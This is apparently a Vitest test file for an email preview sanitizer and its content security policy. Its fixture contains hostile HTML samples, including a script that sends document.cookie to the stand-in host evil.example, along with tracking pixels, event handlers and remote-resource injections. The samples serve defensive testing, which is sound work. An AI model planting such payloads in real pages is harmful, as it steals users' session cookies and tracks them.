import { describe, expect, it } from "vitest";
import { PREVIEW_CSP, buildPreviewDocument, stripActiveContent } from "./safe-preview";

describe("safe email preview", () => {
  it("removes scripts, handlers, remote resources and meta refresh", () => {
    const hostile = [
      '<p onclick="steal()">hi</p>',
      "<script>fetch('https://evil.example/?c='+document.cookie)</script>",
      '<img src="https://tracker.example/pixel.gif" onerror="x()">',
      '<link rel="stylesheet" href="https://evil.example/a.css">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
      '<iframe src="https://evil.example"></iframe>',
      '<a href="https://evil.example">link</a>',
      '<div style="background:url(https://evil.example/x.png)">x</div>',
      "<style>@import url(https://evil.example/a.css);</style>",
    ].join("");
    const out = stripActiveContent(hostile);
    expect(out).not.toMatch(/script|onclick|onerror|evil\.example|tracker|iframe|refresh|@import/i);
    expect(out).toContain("hi");
  });

  it("wraps the body in a document that forbids every request and base override", () => {
    const doc = buildPreviewDocument("<p>Hello</p>");
    expect(doc).toContain(`content="${PREVIEW_CSP}"`);
    expect(PREVIEW_CSP).toContain("default-src 'none'");
    expect(doc).toContain("<p>Hello</p>");
  });
});
